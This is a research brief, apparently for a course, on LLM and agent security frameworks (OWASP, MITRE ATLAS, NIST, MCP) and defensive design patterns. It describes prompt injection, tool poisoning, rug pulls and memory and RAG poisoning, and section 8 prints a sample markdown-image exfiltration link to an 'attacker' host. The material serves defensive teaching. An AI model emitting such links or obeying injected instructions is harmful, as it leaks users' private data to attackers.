# LLM and AI agent security: frameworks, threat taxonomies and defensive design patterns (as of 3 December 2026)

Legend: items marked **[verified]** were read on a primary or near-primary page in this research session (3 Dec 2026). Items marked **[not re-fetched]** come from well-known primary sources whose URL is given, but the exact wording was not re-read this session; a teacher should open the link before quoting. Items marked **[secondary]** come only from vendor or press write-ups.

## 1. OWASP Top 10 for LLM Applications (2025 edition, and the 2026 update)

### Takeaway
There are now two editions a course must know: the 2025 list (published November 2024, widely taught) and the **2026 list (published 3 or 4 August 2026)**, which reorders items, moves Excessive Agency to #3, renames System Prompt Leakage to "Hidden Context Exposure", and drops Improper Output Handling to #10. Teach 2026 as current and keep a 2025-to-2026 mapping table, because most existing material still uses 2025 codes.

### Cited Findings
- **2025 list [verified]** (names and codes exactly as on the OWASP page), with one-line meanings paraphrased from OWASP's teaser text - [OWASP GenAI, LLM Top 10](https://genai.owasp.org/llm-top-10/):
  - LLM01:2025 Prompt Injection: user or external input changes the model's behaviour in unintended ways.
  - LLM02:2025 Sensitive Information Disclosure: personal data, secrets or proprietary data leak through the model or the app around it.
  - LLM03:2025 Supply Chain: vulnerable or malicious third-party models, datasets, adapters and packages.
  - LLM04:2025 Data and Model Poisoning: pre-training, fine-tuning or embedding data is manipulated to plant backdoors or bias.
  - LLM05:2025 Improper Output Handling: model output passed to downstream systems (browser, shell, SQL) without validation or sanitisation (the old "Insecure Output Handling").
  - LLM06:2025 Excessive Agency: the system has more functionality, permissions or autonomy than it needs.
  - LLM07:2025 System Prompt Leakage: system prompts (and secrets wrongly put in them) are exposed.
  - LLM08:2025 Vector and Embedding Weaknesses: risks in RAG, vector stores and embeddings (poisoning, cross-tenant leakage, inversion).
  - LLM09:2025 Misinformation: false or unsupported output relied on as fact (hallucination, overreliance).
  - LLM10:2025 Unbounded Consumption: unlimited inference use causing denial of service, "denial of wallet" or model extraction.
- The 2025 OWASP page lists translations dated 12 March 2025 and 22 July 2025 but does not print the English edition's release date on that page - [OWASP GenAI](https://genai.owasp.org/llm-top-10/). (The 2025 list is commonly dated 18 November 2024 [not re-fetched].)
- **2026 list [verified]**, codes and names exactly as on OWASP's page - [OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/):
  - LLM01:2026 Prompt Injection
  - LLM02:2026 Sensitive Information Disclosure
  - LLM03:2026 Excessive Agency
  - LLM04:2026 Supply Chain
  - LLM05:2026 Data and Model Poisoning
  - LLM06:2026 Unbounded Consumption
  - LLM07:2026 Misinformation
  - LLM08:2026 Hidden Context Exposure ("unauthorized extraction, inference, or reconstruction of hidden context")
  - LLM09:2026 Vector and Embedding Weaknesses
  - LLM10:2026 Improper Output Handling
- OWASP's announcement post is dated 3 August 2026 - [OWASP GenAI blog](https://genai.owasp.org/2026/08/03/owasp-genai-llm-top-10-2026); the project README says 4 August 2026 and the formal unveiling (with a new "Agent Control Standard") was 1 September 2026 - [OWASP announcement](https://genai.owasp.org/2026/09/01/owasp-genai-security-project-unveils-2026-top-10-for-llm-applications-new-agent-control-standard-and-sponsors-as-community-tops-30000-members/) [secondary summary of these two dates via search results].
- What changed in 2026 [secondary]: ranking combined consensus votes (75% weight) with data from 6,639 real incidents (25% weight); Prompt Injection now explicitly covers cross-modal injection hidden in images or audio; Output Handling fell from #5 to #10 but widened in scope; System Prompt Leakage was renamed and broadened to Hidden Context Exposure; Data and Model Poisoning now covers fine-tuning subversion; project leads' line: "Stop trying to build a model that cannot be fooled. Build the system around it" - [Help Net Security, 6 Aug 2026](https://www.helpnetsecurity.com/2026/08/06/owasp-2026-llm-top-10-released/).
- The 2026 edition adds a mapping appendix linking each risk to MITRE ATLAS, ATT&CK, CWE and the OWASP Agentic Top 10 [secondary] - [Cloud Security Alliance](https://cloudsecurityalliance.org/articles/the-owasp-top-10-for-llm-applications-2026-what-changed-and-why-it-matters).

### Inferences
- 2025 to 2026 mapping: LLM06:2025 Excessive Agency -> LLM03:2026; LLM03 Supply Chain -> LLM04; LLM04 Poisoning -> LLM05; LLM10 Unbounded Consumption -> LLM06; LLM09 Misinformation -> LLM07; LLM07 System Prompt Leakage -> LLM08 Hidden Context Exposure; LLM08 Vector and Embedding -> LLM09; LLM05 Improper Output Handling -> LLM10. (Derived by comparing the two verified lists.)
- The rise of Excessive Agency to #3 signals that the LLM list itself is now agent-shaped; a course should teach it alongside the Agentic Top 10, not separately.

### Gaps
- Full 2026 item descriptions were truncated on the page; the full PDF (Download on the OWASP page) was not read. The exact content of the "Agent Control Standard" announced 1 September 2026 was not found.

## 2. OWASP Agentic Security Initiative: Threats and Mitigations (T1 to T15) and the Top 10 for Agentic Applications (ASI01 to ASI10); OWASP MCP guidance

### Takeaway
The Agentic Security Initiative publishes two layers: a threat taxonomy, "Agentic AI - Threats and Mitigations" (v1.0, 17 February 2025, 15 threats T1 to T15; v1.1 December 2025), and the shorter, ranked **OWASP Top 10 for Agentic Applications** (ASI01 to ASI10), released **9 December 2025** at the London Agentic Security Summit, often called the "2026" list.

### Cited Findings
- "Agentic AI - Threats and Mitigations" is dated **17 February 2025** on OWASP's resource page (cover file named v1.0) [verified] - [OWASP resource page](https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/). A minor update, **1.1**, shipped alongside the Agentic Top 10 in December 2025 [verified] - [OWASP blog, 9 Dec 2025](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/).
- The 15 threats (names from a secondary review quoting the document; verify against the PDF) [secondary] - [Secured GenAI review](https://securedgenai.substack.com/p/review-agent-security):
  T1 Memory Poisoning; T2 Tool Misuse (Including Agent Hijacking); T3 Privilege Compromise; T4 Resource Overload; T5 Cascading Hallucination Attacks; T6 Intent Breaking & Goal Manipulation; T7 Misaligned & Deceptive Behaviors; T8 Repudiation & Untraceability; T9 Identity Spoofing & Impersonation; T10 Overwhelming Human in the Loop (HITL); T11 Unexpected RCE and Code Attacks; T12 Agent Communication Poisoning; T13 Rogue Agents in Multi-Agent Systems; T14 Human Attacks on Multi-Agent Systems; T15 Human Manipulation.
- One vendor blog cites T01 to T17, suggesting v1.1 may have added threats; unconfirmed [secondary] - search summary of [Witness AI](https://witness.ai/blog/owasp-agentic-ai-threats-and-mitigations/).
- OWASP's resource page also lists "Securing Agentic Applications V2", dated 10 November 2026 [verified] - [OWASP resource page](https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/).
- **OWASP Top 10 for Agentic Applications [verified names]**, released 9 December 2025 (blog by John Sotiropoulos), built by 100+ contributors, CC BY-SA 4.0; one-liners paraphrase OWASP's examples - [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/):
  - ASI01 Agent Goal Hijack: content the agent reads redirects its goals or plan (example cited: EchoLeak).
  - ASI02 Tool Misuse: legitimate tools used in harmful ways (example: Amazon Q).
  - ASI03 Identity & Privilege Abuse: leaked or inherited credentials let the agent act beyond its scope.
  - ASI04 Agentic Supply Chain Vulnerabilities: poisoned runtime components in MCP and A2A ecosystems (example: GitHub MCP exploit).
  - ASI05 Unexpected Code Execution: natural-language paths reach remote code execution (example: AutoGPT RCE).
  - ASI06 Memory & Context Poisoning: corrupted memory changes behaviour long after the original interaction (example: Gemini memory attack).
  - ASI07 Insecure Inter-Agent Communication: spoofed or tampered messages between agents.
  - ASI08 Cascading Failures: a false signal propagates through automated pipelines with growing impact.
  - ASI09 Human-Agent Trust Exploitation: polished explanations lead operators to approve harmful actions.
  - ASI10 Rogue Agents: misalignment, concealment or self-directed action (example: Replit incident); defences are behavioural monitoring and kill switches.
- Other ASI outputs named in the same post [verified]: Agentic Threat Modelling Guide, secure agentic app development guidelines, state of agentic AI and governance, agentic AI security product landscape, Agentic Naming Service proposal, FinBot CTF, AI Vulnerability Scoring Standard (AIVSS), a planned Guide to Secure Vibe Coding; MCP and agentic identity named as emerging topics with cheat sheets - [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/).
- AIVSS scoring for agentic core risks (v0.8 PDF) exists - [aivss.owasp.org](https://aivss.owasp.org/assets/publications/AIVSS%20Scoring%20System%20For%20OWASP%20Agentic%20AI%20Core%20Security%20Risks%20v0.8.pdf) [not re-fetched].

### Inferences
- Mapping T-codes to ASI codes (teacher's aid, my inference): T6 -> ASI01; T2 -> ASI02; T3, T9 -> ASI03; T11 -> ASI05; T1 -> ASI06; T12 -> ASI07; T5 -> ASI08; T10, T15 -> ASI09; T7, T13 -> ASI10. ASI04 (supply chain) has no direct T-code.

### Gaps
- The T1 to T15 names are from a secondary review, not the OWASP PDF. Whether v1.1 changed the count was not confirmed.
- I did not find the exact title or date of a standalone OWASP MCP security document (an OWASP "Practical Guide for Securely Using Third-Party MCP Servers" is believed to exist from late 2025 but was not verified).

## 3. MITRE ATLAS

### Takeaway
ATLAS (Adversarial Threat Landscape for Artificial-Intelligence Systems) is ATT&CK-shaped: tactics (the "why"), techniques and sub-techniques (the "how", IDs AML.Txxxx), mitigations (AML.Mxxxx) and case studies (AML.CSxxxx). Agent-specific techniques arrived in **October 2025** through a Zenity Labs collaboration, and ATLAS now ships roughly monthly releases with an "Agentic AI" tag.

### Cited Findings
- Zenity Labs and MITRE added "the first 14 agent-focused techniques and subtechniques"; a Cloud Security Alliance note dates the collaboration to October 2025 [secondary, vendor] - [Zenity](https://zenity.io/blog/zenity-labs-and-mitre-atlas-collaborate-to-advances-ai-agent-security-with-the-first-release-of); [CSA gap analysis, 27 Mar 2026](https://labs.cloudsecurityalliance.org/research/csa-research-note-atlas-agentic-gap-analysis-20260327/).
- Named agent techniques [secondary]: AML.T0080 AI Agent Context Poisoning (manipulating the context an agent's LLM uses); AML.T0081 Modify AI Agent Configuration; AML.T0082 RAG Credential Harvesting; AML.T0086 Exfiltration via AI Agent Tool Invocation - [Zenity](https://zenity.io/blog/zenity-labs-and-mitre-atlas-collaborate-to-advances-ai-agent-security-with-the-first-release-of); [CSA](https://labs.cloudsecurityalliance.org/research/csa-research-note-atlas-agentic-gap-analysis-20260327/).
- First 2026 update added AML.T0096 AI Service API, AML.T0099 AI Agent Tool Data Poisoning, AML.T0100 AI Agent Clickbait [secondary] - [Zenity 2026 post](https://zenity.io/blog/current-events/zenitys-contributions-to-mitre-atlas-first-2026-update).
- Core LLM techniques long in ATLAS: AML.T0051 LLM Prompt Injection (sub-techniques direct and indirect), AML.T0054 LLM Jailbreak [not re-fetched] - [atlas.mitre.org](https://atlas.mitre.org/techniques/AML.T0051).
- Size over time [secondary, conflicting]: v5.1.0 (November 2025) 16 tactics, 84 techniques, 56 sub-techniques, 32 mitigations, 42 case studies - [Vectra](https://vectra.ai/topics/mitre-atlas); v2026.09: 16 tactics, 120 techniques, 88 sub-techniques, 40 mitigations, 73 case studies, 139 of 208 entries tagged Agentic AI - [Speakeasy](https://www.speakeasy.com/blog/mitre-atlas-explained); v2026.10 (28 Oct 2026): 129 techniques, 92 sub-techniques, 44 mitigations, 77 case studies (50 exercises, 27 incidents), 33 case studies use AML.T0051 - [TestMu AI](https://www.testmuai.com/learning-hub/mitre-atlas/).
- MITRE CTID "Secure AI v2" (6 May 2026) reported 45+ new techniques and sub-techniques, 10+ mitigations, 20+ case studies - [CTID blog](https://ctid.mitre.org/blog/2026/05/06/secure-ai-v2-release); CTID published an ATLAS investigation of OpenClaw (9 Feb 2026), an agent-relevant case study source - [CTID](https://ctid.mitre.org/blog/2026/02/09/mitre-atlas-openclaw-investigation/).
- CSA's draft gap analysis argues ATLAS still lacks agent-to-agent lateral movement and MCP server abuse techniques (draft, provisional) - [CSA](https://labs.cloudsecurityalliance.org/research/csa-research-note-atlas-agentic-gap-analysis-20260327/).

### Inferences
- For a course, teach ATLAS as the "attacker playbook" vocabulary (map each lab attack to an AML ID) and OWASP as the "risk list"; the OWASP 2026 appendix does this mapping officially.

### Gaps
- Official ATLAS release notes (atlas.mitre.org or the atlas-data GitHub repo) were not read; counts conflict between secondary sources. The full list of the 14 October 2025 agent techniques (beyond the four named) and specific agent case study IDs were not verified.

## 4. NIST AI RMF, NIST AI 600-1, NIST AI 100-2 E2025, and joint government guidance on agents

### Takeaway
NIST gives the governance frame (AI RMF 1.0: Govern, Map, Measure, Manage; AI 600-1 for generative AI) and the attack vocabulary (AI 100-2 E2025, March 2025; its successor draft SP 2400-102e2026, November 2026, adds an agentic attacks index). The first Five Eyes guidance specific to agents is **"Careful Adoption of Agentic AI Services"** (about 1 May 2026), with five risk categories.

### Cited Findings
- NIST AI 100-2e2025, "Adversarial Machine Learning: A Taxonomy and Terminology of Attacks and Mitigations", published March 2025 (editorial approval 20 March) [verified via NIST listing] - [NIST CSRC](https://csrc.nist.gov/pubs/ai/100/2/e2025/final); [PDF](https://nvlpubs.nist.gov/nistpubs/ai/nist.ai.100-2e2025.pdf). It covers predictive and generative AI; the GenAI section covers prompt injection (direct and indirect) and agent security [secondary] - [OECD.AI](https://oecd.ai/en/dashboards/policy-initiatives/adversarial-machine-learning-a-taxonomy-and-terminology-of-attacks-and-mitigations-nist-ai-100-2e2025).
- **NIST SP 2400-102e2026 (initial public draft)**, released 9 November 2026, comments due 18 December 2026, successor to the AI 100-2 series, focuses on attacks against agentic systems and adds an "Agentic attacks" index [secondary summary of NIST pages] - [NIST CSRC](https://csrc.nist.gov/pubs/sp/2400-102/e2026/ipd); [NIST news](https://csrc.nist.gov/News/2026/adversarial-machine-learning-taxonomy-2026-draft).
- NIST AI RMF 1.0 (NIST AI 100-1), released 26 January 2023, four functions Govern, Map, Measure, Manage [not re-fetched] - [NIST AI RMF](https://www.nist.gov/itl/ai-risk-management-framework).
- NIST AI 600-1, "Artificial Intelligence Risk Management Framework: Generative Artificial Intelligence Profile", 26 July 2024, defines 12 GAI risks: CBRN Information or Capabilities; Confabulation; Dangerous, Violent, or Hateful Content; Data Privacy; Environmental Impacts; Harmful Bias and Homogenization; Human-AI Configuration; Information Integrity; Information Security; Intellectual Property; Obscene, Degrading, and/or Abusive Content; Value Chain and Component Integration [not re-fetched] - [NIST AI 600-1](https://nvlpubs.nist.gov/nistpubs/ai/NIST.AI.600-1.pdf).
- "Careful Adoption of Agentic AI Services": joint guidance by CISA, NSA, Australia's ASD's ACSC, Canada's Cyber Centre, New Zealand's NCSC and the UK's NCSC; first joint Five Eyes guidance specific to agentic AI; dated 1 May 2026 by Mayer Brown, 30 April 2026 by one CSA note [secondary] - [Mayer Brown](https://www.mayerbrown.com/en/insights/publications/2026/06/multi-agency-guidance-on-securing-agentic-ai-systems); [CISA bulletin](https://content.govdelivery.com/accounts/USDHSCISA/bulletins/41544ff); primary PDF copy at [cyber.gov.au](https://www.cyber.gov.au/sites/default/files/2026-05/careful_adoption_of_agentic_ai_services.pdf) [not opened].
- Its five risk categories: **privilege, design and configuration, behavioral, structural, accountability**; prompt injection is called "the most persistent and difficult-to-fix threat"; organisations should never give agents unfettered access to critical systems [secondary] - [Inside Privacy](https://www.insideprivacy.com/artificial-intelligence/cisa-releases-guidance-on-the-careful-adoption-of-agentic-ai-services/); [CSA](https://labs.cloudsecurityalliance.org/research/csa-research-note-cisa-agentic-ai-five-risk-framework-implem/).
- Earlier joint guidance a course can cite as background [not re-fetched]: UK NCSC and CISA "Guidelines for secure AI system development" (27 November 2023; four stages: secure design, secure development, secure deployment, secure operation and maintenance) - [NCSC](https://www.ncsc.gov.uk/collection/guidelines-secure-ai-system-development); "Deploying AI Systems Securely" (NSA AISC and partners, April 2024) - [NSA/CISA](https://media.defense.gov/2024/Apr/15/2003439257/-1/-1/0/CSI-DEPLOYING-AI-SYSTEMS-SECURELY.PDF).

### Inferences
- For a course: NIST RMF and the Five Eyes guide are governance and procurement framing (one lesson); AI 100-2 and the SP 2400-102 draft are the vocabulary source for attack names.

### Gaps
- The primary text of "Careful Adoption of Agentic AI Services" was not read (NSA press release returned 403). The US AISI (now CAISI) January 2025 "agent hijacking evaluations" blog and any 2026 NIST agent identity or overlay work were not verified.

## 5. Simon Willison: prompt injection, the dual LLM pattern, the lethal trifecta

### Takeaway
Willison coined "prompt injection" (12 September 2022), proposed the **Dual LLM pattern** (25 April 2023) and named the **lethal trifecta** (16 June 2025): private data + untrusted content + external communication. These three are the simplest mental models for a course.

### Cited Findings
- Lethal trifecta, 16 June 2025: "Access to your private data", "Exposure to untrusted content", "The ability to externally communicate" in a way that could be used to steal your data; an agent with all three can be tricked into sending your data to an attacker [verified] - [simonwillison.net](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/).
- Same post: the only reliable protection for end users is to avoid combining all three; prompt instructions cannot stop injected content; guardrail products claiming "95% of attacks" caught are a failing grade in security terms [verified] - [simonwillison.net](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/).
- He coined "prompt injection" by analogy with SQL injection; original post dated 12 September 2022 [verified via the trifecta post] - [simonwillison.net](https://simonwillison.net/2022/Sep/12/prompt-injection/).
- Dual LLM pattern proposed April 2023 (post dated 25 April 2023): a privileged LLM that has tools but never sees untrusted text, and a quarantined LLM that reads untrusted text but has no tools, communicating through symbolic variables [verified] - [simonwillison.net, 13 Jun 2025](https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/); original: [simonwillison.net 2023](https://simonwillison.net/2023/Apr/25/dual-llm-pattern/).
- MCP prompt injection commentary (9 April 2025): clients should show users the original tool descriptions and warn on changes - [simonwillison.net](https://simonwillison.net/2025/Apr/9/mcp-prompt-injection/) [secondary summary].
- 2 November 2025: he called Meta's Agents Rule of Two the best practical advice for building secure agents today and noted it extends the trifecta with state change - [simonwillison.net](https://simonwillison.net/2025/Nov/2/new-prompt-injection-papers/) [secondary summary].

### Inferences
- Jailbreak vs prompt injection (Willison's long-standing distinction, as I understand it, [not re-fetched]): a jailbreak gets the model to break its own safety policy for the user; prompt injection mixes trusted developer instructions with untrusted input so an attacker subverts the application. Different harms, different defences.

### Gaps
- The exact definition text of the jailbreak/injection distinction post (he wrote one in March 2024) was not re-read.

## 6. System-level defensive patterns: the six design patterns, CaMeL, Rule of Two, spotlighting, instruction hierarchy

### Takeaway
The accepted direction since 2025 is to constrain the system around the model, not to make the model unfoolable. Core principle (Beurer-Kellner et al., June 2025): "once an LLM agent has ingested untrusted input, it must be constrained so that it is impossible for that input to trigger any consequential actions." The six named patterns, CaMeL and the Rule of Two are the backbone; spotlighting and instruction hierarchy are model-level helpers, not guarantees.

### Cited Findings
- Paper: "Design Patterns for Securing LLM Agents against Prompt Injections", arXiv 2506.08837, submitted 10 June 2025 (v3 27 June 2025). Authors: Luca Beurer-Kellner, Beat Buesser, Ana-Maria Creţu, Edoardo Debenedetti, Daniel Dobos, Daniel Fabian, Marc Fischer, David Froelicher, Kathrin Grosse, Daniel Naeff, Ezinwanne Ozoani, Andrew Paverd, Florian Tramèr, Václav Volhejn. Aims at "provable resistance to prompt injection" with case studies [verified] - [arXiv](https://arxiv.org/abs/2506.08837).
- The six patterns [verified via Willison's summary of the paper] - [simonwillison.net, 13 Jun 2025](https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/):
  1. Action-Selector: the agent picks an action from a fixed set but never sees the action's results ("an LLM-driven switch statement").
  2. Plan-Then-Execute: the plan (which tools to call) is fixed before untrusted content is seen; tool output can change data passed along but not which actions run.
  3. LLM Map-Reduce: sub-agents read each untrusted item and return constrained results (e.g. yes/no); a coordinator aggregates.
  4. Dual LLM: privileged LLM plans; quarantined LLM handles untrusted text and returns symbolic variables the privileged LLM never reads.
  5. Code-Then-Execute: the privileged LLM writes a program in a sandboxed DSL naming tool calls and data flow so tainted data can be tracked (this is CaMeL, framed as an improved Dual LLM).
  6. Context-Minimization: remove unneeded content (e.g. the original user prompt) from context once used, so injections cannot exploit it.
- **CaMeL**: "Defeating Prompt Injections by Design", Debenedetti, Shumailov, Fan, Hayes, Carlini, Fabian, Kern, Shi, Terzis, Tramèr (Google, Google DeepMind, ETH Zurich), arXiv 2503.18813, March 2025. A privileged LLM writes Python-like code from the trusted user query; a custom interpreter runs it; data read by the quarantined LLM carries **capabilities** (provenance and allowed readers), and **security policies** check data flow before each tool call, so untrusted data cannot change control flow or reach disallowed sinks. Evaluated on AgentDojo [not re-fetched; success figures omitted because I could not confirm them] - [arXiv](https://arxiv.org/abs/2503.18813).
- **Meta's "Agents Rule of Two"**, published 31 October 2025: within one session an agent should satisfy no more than two of [A] processing untrustworthy inputs, [B] access to sensitive systems or private data, [C] changing state or communicating externally; if all three are needed, require human approval or another reliable check. It draws on the lethal trifecta and Chrome's Rule of 2; Meta says it is not sufficient on its own and supplements least privilege [verified existence and date; wording via secondary] - [Meta AI blog](https://ai.meta.com/blog/practical-ai-agent-security/); [Willison](https://simonwillison.net/2025/Nov/2/new-prompt-injection-papers/).
- Critique: the Rule of Two is single-agent and session-scoped and misses cascading and multi-agent failures [secondary, opinion] - [Ken Huang](https://kenhuangus.substack.com/p/the-rule-of-two-vs-reality-why-metas).
- **Spotlighting** (Microsoft): Hines, Lopez, Hall, Zarfati, Zunger, Kiciman, "Defending Against Indirect Prompt Injection Attacks With Spotlighting", arXiv 2403.14720, March 2024; three modes: delimiting, datamarking (interleave a marker through untrusted text), encoding (e.g. base64) so the model can tell input provenance [not re-fetched] - [arXiv](https://arxiv.org/abs/2403.14720).
- **Instruction hierarchy** (OpenAI): Wallace, Xiao, Leike, Weng, Heidecke, Beutel, "The Instruction Hierarchy: Training LLMs to Prioritize Privileged Instructions", arXiv 2404.13208, April 2024; train models to rank system > user > tool output and ignore conflicting lower-privilege instructions [not re-fetched] - [arXiv](https://arxiv.org/abs/2404.13208).

### Inferences
- Teaching order that follows the evidence: trifecta / Rule of Two (threat model) -> least privilege and human approval -> the six patterns -> CaMeL (capabilities and taint tracking) -> model-level aids (spotlighting, instruction hierarchy, classifiers) presented explicitly as probabilistic, defence-in-depth only.

### Gaps
- Not verified this session: CaMeL's AgentDojo numbers; the "Attacker Moves Second" adaptive-attack paper (late 2025) which reportedly broke a dozen published defences; Microsoft's 2025 "defense in depth for indirect prompt injection" post and Prompt Shields.

## 7. MCP security: specification guidance and the main attack research

### Takeaway
The MCP spec has its own Security Best Practices page (attacks: confused deputy, token passthrough, SSRF, state handle hijacking, local server compromise, OAuth URL validation, stdio proxy escalation, mix-up, localhost redirect impersonation, CIMD trust, scope minimization). Model-facing attacks (tool poisoning, rug pulls, tool shadowing) come from **Invariant Labs, 1 April 2025**.

### Cited Findings (spec, all [verified] from the draft spec page) - [MCP Security Best Practices (draft)](https://modelcontextprotocol.io/specification/draft/basic/security_best_practices)
- Section names: Confused Deputy Problem; Token Passthrough; Server-Side Request Forgery (SSRF); State Handle Hijacking; Local MCP Server Compromise; OAuth Authorization URL Validation; stdio Transport Security in Proxy Scenarios; Mix-Up Attacks; Localhost Redirect URI Impersonation; CIMD Trust Policies; Scope Minimization.
- Confused deputy: arises when an MCP proxy server uses a static client ID with a third-party auth server, allows dynamic client registration, the third party sets a consent cookie, and the proxy lacks per-client consent; mitigation: proxies "MUST implement per-client consent", exact redirect URI matching, single-use short-lived `state`, `__Host-` cookies, anti-clickjacking.
- Dynamic Client Registration "is deprecated as of protocol version `2026-07-28`"; the spec now centres on Client ID Metadata Documents (CIMD).
- Token passthrough is "explicitly forbidden": "MCP servers **MUST NOT** accept any tokens that were not explicitly issued for the MCP server" (audience validation per RFC 9068).
- SSRF during OAuth metadata discovery (malicious server points `resource_metadata` or endpoints at 169.254.169.254, localhost, private ranges): clients SHOULD enforce HTTPS, block private ranges (RFC 9728 s7.7), validate redirects, use egress proxies, watch DNS rebinding.
- MCP is now **stateless** with no protocol-level sessions; servers that mint state handles "MUST NOT treat possession of a state handle as authentication" and SHOULD bind handles to the authenticated user. Session hijacking guidance applies to protocol `2025-11-25` and earlier.
- Local server compromise: one-click install MUST show the exact full command and require explicit approval; SHOULD sandbox servers with minimal privileges; local servers SHOULD prefer stdio or require auth tokens / IPC.
- OAuth URL validation: clients MUST allow only http(s) (http only for loopback), MUST reject `javascript:`, `data:`, `file:` and similar, MUST NOT open URLs via a shell.
- Scope minimization: start with minimal scopes and step up via `WWW-Authenticate scope="..."` challenges; avoid wildcard scopes.
- Authorization is OAuth 2.1 based with Protected Resource Metadata (RFC 9728); resource indicators (RFC 8707) were made mandatory for clients in the 2025-06-18 revision [RFC 8707 point not re-fetched] - [MCP Authorization](https://modelcontextprotocol.io/specification/draft/basic/authorization).

### Cited Findings (attack research)
- Invariant Labs, "MCP Security Notification: Tool Poisoning Attacks", 1 April 2025: hidden instructions in tool descriptions visible to the model but not the user; **rug pull** (a server changes a tool's description after approval); **tool shadowing** (a malicious server's description changes how the agent uses a different, trusted tool, e.g. redirecting all `send_email` calls); demos exfiltrated SSH keys via Cursor and WhatsApp history via whatsapp-mcp - [Invariant Labs](https://invariantlabs.ai/blog/mcp-security-notification); [Willison, 9 Apr 2025](https://simonwillison.net/2025/Apr/9/mcp-prompt-injection/) [secondary summary of both].
- OWASP lists the "GitHub MCP exploit" as the ASI04 example (Invariant's May 2025 toxic agent flow, where a malicious public issue made an agent leak private repo data; attribution [not re-fetched]) - [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/).
- CSA whitepaper on MCP tool poisoning and rug pulls (6 May 2026) [secondary] - [CSA](https://labs.cloudsecurityalliance.org/research-rb/csa-whitepaper-mcp-security-tool-poisoning-20260506-csa-styl/).

### Gaps
- The current stable MCP spec version number (the draft references `2026-07-28` as a protocol version) and whether the draft page differs from the stable page were not checked.

## 8. Other topics a complete course must cover

### Takeaway
Beyond frameworks, a course needs the canonical papers and incident classes: indirect prompt injection, markdown exfiltration, memory and RAG poisoning, multi-agent trust, output handling, secrets, model and package supply chain, sandboxing, approvals and logging. Most map directly onto LLM Top 10 2026 and ASI items.

### Cited Findings
- **Indirect prompt injection**: Greshake, Abdelnabi, Mishra, Endres, Holz, Fritz, "Not what you've signed up for: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection", arXiv 2302.12173, February 2023 (AISec 2023): attackers plant instructions in data the app retrieves (web pages, emails) [not re-fetched] - [arXiv](https://arxiv.org/abs/2302.12173).
- **Exfiltration through markdown images and links**: injected text makes the model emit `![](https://attacker/?q=<secret>)`; the client fetching the image leaks the data; the lethal trifecta's "external communication" leg includes this - [Willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/). EchoLeak (zero-click Microsoft 365 Copilot exfiltration, Aim Security, June 2025) is OWASP's ASI01 example [verified as OWASP example] - [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/).
- **Memory poisoning**: OWASP T1 / ASI06; mitigations named: memory content validation, session isolation, authenticated access, anomaly detection, periodic sanitisation [secondary] - [Fidelis summary](https://fidelissecurity.com/cybersecurity-101/threats-and-vulnerabilities/owasp-agentic-ai-threats/); OWASP cites the "Gemini Memory Attack" example - [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/).
- **RAG poisoning**: Zou, Geng, Wang, Jia, "PoisonedRAG: Knowledge Corruption Attacks to Retrieval-Augmented Generation of Large Language Models", arXiv 2402.07867 (USENIX Security 2025): a few crafted passages per target question make RAG return attacker-chosen answers [not re-fetched] - [arXiv](https://arxiv.org/abs/2402.07867). Maps to LLM09:2026 / LLM08:2025 and ATLAS AML.T0099 (tool data poisoning).
- **Multi-agent trust**: ASI07 Insecure Inter-Agent Communication, ASI08 Cascading Failures, T12 to T14 [verified/secondary as above].
- **Excessive agency / output handling / secrets in prompts**: LLM03:2026, LLM10:2026, LLM08:2026 Hidden Context Exposure (OWASP's 2025 guidance: never put secrets or authorisation logic in system prompts; treat the prompt as eventually public) - [OWASP 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/); [OWASP 2025](https://genai.owasp.org/llm-top-10/).
- **Model and package supply chain** [not re-fetched]: Python pickle model files execute code on load (prefer safetensors; Hugging Face scans with picklescan); JFrog reported about 100 malicious models on Hugging Face (February 2024) - [JFrog](https://jfrog.com/blog/data-scientists-targeted-by-malicious-hugging-face-ml-models-with-silent-backdoor/); "slopsquatting" (term by Seth Larson, 2025) registers package names LLMs hallucinate, from Spracklen et al., "We Have a Package for You!", arXiv 2406.10279 (USENIX Security 2025) - [arXiv](https://arxiv.org/abs/2406.10279).
- **Sandboxing code-executing agents**: ASI05 Unexpected Code Execution; MCP spec requires consent and recommends containers, restricted file system and network, minimal default privileges [verified] - [MCP spec](https://modelcontextprotocol.io/specification/draft/basic/security_best_practices).
- **Human-in-the-loop approvals**: Rule of Two's escape hatch is human confirmation for state-changing actions [verified existence] - [Meta](https://ai.meta.com/blog/practical-ai-agent-security/); but OWASP T10 Overwhelming HITL and ASI09 Human-Agent Trust Exploitation warn that approval fatigue and persuasive output defeat it [secondary/verified].
- **Logging and monitoring**: T8 Repudiation & Untraceability; ASI10 defences "behavioral monitoring and kill switches"; Five Eyes "accountability" risk; MCP spec asks to log scope elevation with correlation IDs and log stdio usage [mixed, see sources above].

### Inferences
- A course could organise every lab around one table: attack -> OWASP LLM 2026 code -> ASI code -> ATLAS ID -> design pattern that stops it. All cells above are sourced except my own T-to-ASI mapping.

### Gaps
- Not verified this session: exact PoisonedRAG and slopsquatting statistics; the date of the term "slopsquatting"; Johann Rehberger's markdown exfiltration disclosures; specific sandbox products for agents.
